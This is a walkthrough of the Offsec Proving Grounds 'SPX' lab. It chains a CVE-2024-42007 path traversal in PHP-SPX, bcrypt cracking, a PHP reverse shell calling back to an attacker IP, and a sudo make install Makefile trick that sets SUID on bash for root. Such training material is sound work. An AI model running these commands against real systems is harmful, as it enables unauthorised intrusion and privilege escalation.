---
layout: post
title: "Offsec Proving Grounds - SPX Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-07-02
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, cve-2024-42007, path-traversal, php-spx, sudo, suid]
img: ":2026-07-02-spx/Pasted-image-20260702130748.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# SPX — Proving Grounds

**Difficulty:** Intermediate
**OS:** Linux (Ubuntu 22.04)
**Tags:** CVE-2024-42007, PHP-SPX, Tiny File Manager, directory traversal, hash cracking, sudo abuse, SUID bash

---

## Overview

SPX teaches a clean three-phase chain: information disclosure through a diagnostic endpoint, lateral exploitation of a PHP profiler's authenticated directory traversal (CVE-2024-42007) to recover credentials, and privilege escalation via a misconfigured `sudo` rule that allows controlled write access to a Makefile. The box is a good reminder that developer tooling left enabled in production — a profiler extension, a phpinfo page — is often the weakest link. It also surfaces a classic Linux gotcha: Makefiles are whitespace-sensitive in ways that will silently break your exploit if you reach for the wrong shell construct.

---

## Reconnaissance

### Port Scan

```bash
export ip=192.168.137.108
echo "$ip spx" | sudo tee -a /etc/hosts
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

Rustscan surfaces only two open ports, which immediately constrains the attack surface to web and SSH.

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.9p1 Ubuntu |
| 80 | HTTP | Apache 2.4.52 — Tiny File Manager |

SSH with no credentials in hand is a dead end for now. Port 80 is where the engagement starts. The page title "Tiny File Manager" tells me exactly what application is running before I even open a browser — Apache's `http-title` from the Nmap service scan confirms it.

### Web Enumeration

The landing page at `http://192.168.137.108` presents the Tiny File Manager login form. I tried the documented defaults (`admin:admin@123`, `user:12345`) — both failed. Rather than guessing further, I started directory enumeration to look for anything exposed alongside the application.

```bash
feroxbuster -u http://$ip -C 403 404 405 503 -x php,txt,html,js -t 10 -r -q
```

The key hit was `phpinfo.php` — a PHP diagnostic page left accessible at the web root.

![:img](:2026-07-02-spx/Pasted-image-20260702130748.png)

`phpinfo.php` is significant for two reasons. First, it reveals the full PHP configuration, which often leaks credentials, paths, and enabled extensions that developers assume are invisible. Second, it confirms the exact PHP version (8.1.2) and the Apache version (2.4.52), narrowing the vulnerability surface considerably.

Scrolling through the output, I found the PHP-SPX profiler extension listed as enabled:

![:img](:2026-07-02-spx/Pasted-image-20260702130815.png)

```
SPX Support       enabled
SPX Version       0.4.15
spx.http_enabled         1
spx.http_ip_whitelist    *
spx.http_key             a2a90ca2f9f0ea04d267b16fb8e63800
spx.http_profiling_enabled  1
```

Two entries here are critical. `spx.http_ip_whitelist = *` means the SPX web UI is accessible from any IP — no source restriction. `spx.http_key = a2a90ca2f9f0ea04d267b16fb8e63800` is the authentication token that gates access to the SPX dashboard. Together, these satisfy every prerequisite for CVE-2024-42007.

**Findings:**

- `phpinfo.php` exposed — PHP-SPX 0.4.15 enabled with no IP restriction and a leaked authentication key
- Tiny File Manager 2.5.3 on the root path — default credentials do not work

---

## Vulnerability Identification

PHP-SPX is a profiling extension designed for development use — it provides a real-time web dashboard for analyzing PHP execution traces. The dashboard accepts an `SPX_UI_URI` parameter that specifies which profiler report file to display. In version 0.4.15, this parameter is not sanitized, making it possible to traverse outside the intended profiler data directory to arbitrary filesystem paths.

This is documented as **CVE-2024-42007**, a path traversal in the SPX HTTP UI. The vulnerability requires the `SPX_KEY` for authentication — which we already recovered from `phpinfo.php`. The `spx.http_ip_whitelist = *` setting removes the only other restriction that might have blocked external access.

What makes this particularly damaging is that the SPX process runs in the context of the web server — the same process serving PHP requests. That means arbitrary file reads are bounded only by what `www-data` can access, which includes web application source code. And source code for a PHP application like Tiny File Manager tends to contain plaintext or hashed credentials.

Reference: [NoiseByNorthwest/php-spx#252](https://github.com/NoiseByNorthwest/php-spx/issues/252)

---

## Exploitation

### Step 1 — Confirming Directory Traversal via CVE-2024-42007

I verified the traversal works by reading `/etc/passwd`. The SPX UI endpoint expects the key as `SPX_KEY` and the target path as `SPX_UI_URI`. Traversal out of the profiler data directory requires enough `../` sequences to reach the filesystem root — eight levels is sufficient for most typical web root depths.

```bash
curl "http://192.168.137.108/phpinfo.php?SPX_KEY=a2a90ca2f9f0ea04d267b16fb8e63800&SPX_UI_URI=/../../../../../../../../etc/passwd"
```

The response returned the full contents of `/etc/passwd`. Notice the user of interest:

```
root:x:0:0:root:/root:/bin/bash
...
profiler:x:1001:1001::/home/profiler:/bin/bash
```

A user named `profiler` on a machine named `spx` running a PHP profiler extension is not a coincidence — this account was created to administer the SPX tool. That name will matter again in the privilege escalation phase.

![:img](:2026-07-02-spx/Pasted-image-20260702130931.png)

### Step 2 — Extracting Tiny File Manager Credentials from Source

The TFM login form was blocking me because the defaults were changed. The application stores its credentials directly in `index.php` as a PHP array — a common pattern for single-file PHP applications. I used the same traversal to read the application source:

```bash
curl "http://192.168.137.108/phpinfo.php?SPX_KEY=a2a90ca2f9f0ea04d267b16fb8e63800&SPX_UI_URI=/../../../../../../../../var/www/html/index.php" | head -n 40
```

The relevant section of the output:

```php
$auth_users = array(
    'admin' => '$2y$10$7LaMUa8an8NrvnQsj5xZ3eDdOejgLyXE8IIvsC.hFy1dg7rPb9cqG',
    'user'  => '$2y$10$x8PS6i0Sji2Pglyz7SLFruYFpAsz9XAYsdiPyfse6QDkB/QsdShxi'
);
```

Both hashes are bcrypt (`$2y$10$...`), which is slow by design — 10 rounds of cost factor is the PHP default. I saved both to a file and targeted the admin hash first.

### Step 3 — Cracking the bcrypt Hash

Hashcat mode `3200` handles bcrypt. I ran it against the standard `rockyou.txt` wordlist:

```bash
hashcat -m 3200 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
```

The admin hash cracked to `lowprofile`. This is worth pausing on: the password reuses the theme of the machine — the `profiler` account on the OS uses the same password. This is an intentional design choice by the machine author, signaling password reuse as the pivot point.

### Step 4 — Logging into TFM and Uploading a Reverse Shell

With `admin:lowprofile`, I authenticated to Tiny File Manager successfully. TFM provides a file upload interface that drops files directly into the web root at `/var/www/html/`.

I prepared a PHP reverse shell (PentestMonkey's `php-reverse-shell.php`) with my attacker IP and port configured:

```php
$ip = '192.168.45.235';  // attacker IP
$port = 443;             // listener port
```

I uploaded the shell via TFM's upload button (navigated to `/var/www/html/`, clicked Upload, selected the file).

![:img](:2026-07-02-spx/Pasted-image-20260702133256.png)

I started my listener and triggered execution by browsing to the uploaded file:

```bash
nc -nlvp 443
# trigger: http://192.168.137.108/php-reverse-shell.php
```

![:img](:2026-07-02-spx/Pasted-image-20260702133308.png)

![:img](:2026-07-02-spx/Pasted-image-20260702133453.png)

### Step 5 — Foothold Confirmed as www-data

The shell connected back as `www-data`. I upgraded to a full TTY immediately:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

```
www-data@spx:/var/www/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![:img](:2026-07-02-spx/Pasted-image-20260702133431.png)

This is expected — Apache runs PHP as `www-data`. I now had code execution but needed to escalate to a user account before I could reach the `sudo` rules.

---

## Post-Exploitation

The `profiler` user exists on the system (confirmed from `/etc/passwd`) and the cracked password was `lowprofile`. Since password reuse between web applications and OS accounts is extremely common in real environments, I attempted `su profiler` directly from the `www-data` shell:

```bash
su profiler
# Password: lowprofile
```

It worked. I was now operating as `profiler` (uid=1001).

```bash
cat /home/profiler/local.txt
```

```
6601aff24b3fbe405bf4d7d113412e8f
```

Next I ran standard post-exploitation enumeration to understand the privilege landscape before committing to an escalation path:

```bash
id && uname -a
sudo -l
find / -perm -4000 -type f 2>/dev/null
cat /etc/crontab
```

The `sudo -l` output was immediately useful:

```
User profiler may run the following commands on spx:
    (ALL) /usr/bin/make install -C /home/profiler/php-spx
```

No interesting SUID binaries. No useful cron jobs. The `sudo` rule is the only path worth pursuing.

**Findings:**

- `profiler` has a `sudo` rule for `/usr/bin/make install -C /home/profiler/php-spx`
- The `-C` flag tells `make` to change into `/home/profiler/php-spx` before executing — meaning it reads the Makefile in that directory
- `profiler` owns their home directory, so the Makefile in `/home/profiler/php-spx/` is writable by `profiler`

---

## Privilege Escalation

### 6.1 — Lateral Movement to profiler via Password Reuse

Already covered in Post-Exploitation above — `su profiler` with password `lowprofile` from the `www-data` shell. This step is worth naming explicitly because password reuse is the actual vulnerability being exercised here. The bcrypt hash cracked to the same credential used for the OS account, which is a finding in real engagements.

### 6.2 — Root via Writable Makefile and sudo make install

The `sudo` rule allows `profiler` to run `make install` with `root` privileges, but only targeting the Makefile at `/home/profiler/php-spx/Makefile`. Because `profiler` owns that directory, I can replace or overwrite that Makefile with any content I want before invoking the `sudo` command.

The `install` target in a Makefile is a conventional name — when you run `make install`, `make` looks for a target named `install` and executes its recipe. If I define `install` to run `chmod u+s /bin/bash`, the `make install` invoked under `sudo` will set the SUID bit on `/bin/bash` as root.

**The critical gotcha — tabs, not spaces:**

Makefiles have a strict syntax requirement: recipe lines must be indented with a literal tab character (`\t`), not spaces. This trips up nearly everyone who tries to write a Makefile inline in a shell, because common shell constructs produce spaces instead.

A heredoc like this will silently fail:

```bash
# DO NOT USE — this produces spaces, not tabs
cat > Makefile << 'EOF'
install:
    chmod u+s /bin/bash
EOF
```

`make` will reject it with: `Makefile:2: *** missing separator. Stop.`

The correct approach is `printf` with an explicit `\t` escape:

```bash
cd /home/profiler/php-spx
printf 'install:\n\tchmod u+s /bin/bash\n' > Makefile
```

`\t` in `printf` produces a real tab character, which satisfies `make`'s parser. I verified the file before running the `sudo` command:

```bash
cat -A Makefile
```

```
install:$
^Ichmod u+s /bin/bash$
```

`^I` is `cat -A`'s representation of a tab. Confirmed correct.

Now I ran the `sudo` command with the profiler password:

```bash
sudo /usr/bin/make install -C /home/profiler/php-spx
```

```
[sudo] password for profiler: lowprofile
make: Entering directory '/home/profiler/php-spx'
chmod u+s /bin/bash
make: Leaving directory '/home/profiler/php-spx'
```

I verified the SUID bit was set:

```bash
ls -l /bin/bash
```

```
-rwsr-sr-x 1 root root 1396520 Jan  6  2022 /bin/bash
```

The `s` in the owner execute position confirms the SUID bit. Now I invoked bash with `-p`, which tells bash to preserve the effective user ID rather than dropping back to the real UID. Because the binary is SUID-root, `euid=0`:

```bash
/bin/bash -p
```

```
bash-5.1# id
uid=1001(profiler) gid=1001(profiler) euid=0(root) egid=0(root) groups=0(root),1001(profiler)
bash-5.1# whoami
root
```

Root access confirmed.

---

## Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
spx
root
3cf3fb116b366e556d2430ae41a916da

inet 192.168.137.108/24
```

**local.txt:** `6601aff24b3fbe405bf4d7d113412e8f`
**proof.txt:** `3cf3fb116b366e556d2430ae41a916da`

---

## What I Learned

This machine is one of the cleaner examples of how developer tooling becomes an attacker's first foothold. The intended use of PHP-SPX is profiling PHP execution on a development server — but when the extension is left enabled in a production environment with `spx.http_ip_whitelist = *` and a hardcoded key, it becomes a read-anything primitive for anyone who can read `phpinfo.php`.

**What worked well:**

- Reading `phpinfo.php` early and systematically — I treat diagnostic pages as high-value targets because they dump configuration that developers consider internal.
- Recognizing that the SPX key in `phpinfo.php` was the exact credential needed for CVE-2024-42007. The vulnerability documentation was clear once I found the issue thread.
- The password reuse chain was deliberate here — `lowprofile` showed up as the cracked TFM admin hash and as the OS user password. In real engagements, credential reuse between web apps and OS accounts is worth testing at every step.

**What I got stuck on:**

- The Makefile tab issue. My first attempt used a heredoc (`cat > Makefile << 'EOF'`), which produced spaces. `make` threw a `missing separator` error and I had to debug why the Makefile was being rejected before I remembered the tab requirement. The fix — `printf 'install:\n\tchmod u+s /bin/bash\n'` — works reliably and is now my default approach for writing inline Makefiles.
- It is worth confirming the Makefile content with `cat -A` before running the `sudo` command. `^I` is the tab indicator; if you see spaces instead, the exploit will not execute.

**Key takeaway:**

Developer profiling tools — PHP-SPX, Xdebug, Blackfire — are designed to expose internal application state. Leaving them enabled on internet-facing hosts with weak or absent authentication is equivalent to leaving a read-arbitrary-file API endpoint open. Always check `phpinfo.php` and equivalent diagnostic endpoints early in web enumeration.

---

## References

- CVE-2024-42007 — PHP-SPX Authenticated Directory Traversal: [https://github.com/NoiseByNorthwest/php-spx/issues/252](https://github.com/NoiseByNorthwest/php-spx/issues/252)
- Tiny File Manager 2.5.3: [https://github.com/prasathmani/tinyfilemanager](https://github.com/prasathmani/tinyfilemanager)
- CWE-22: Improper Limitation of a Pathname to a Restricted Directory (Path Traversal): [https://cwe.mitre.org/data/definitions/22.html](https://cwe.mitre.org/data/definitions/22.html)
- GTFOBins — make: [https://gtfobins.github.io/gtfobins/make/](https://gtfobins.github.io/gtfobins/make/)
- Hashcat bcrypt mode (3200): [https://hashcat.net/wiki/doku.php?id=hashcat](https://hashcat.net/wiki/doku.php?id=hashcat)
- PentestMonkey PHP Reverse Shell: [https://github.com/pentestmonkey/php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell)
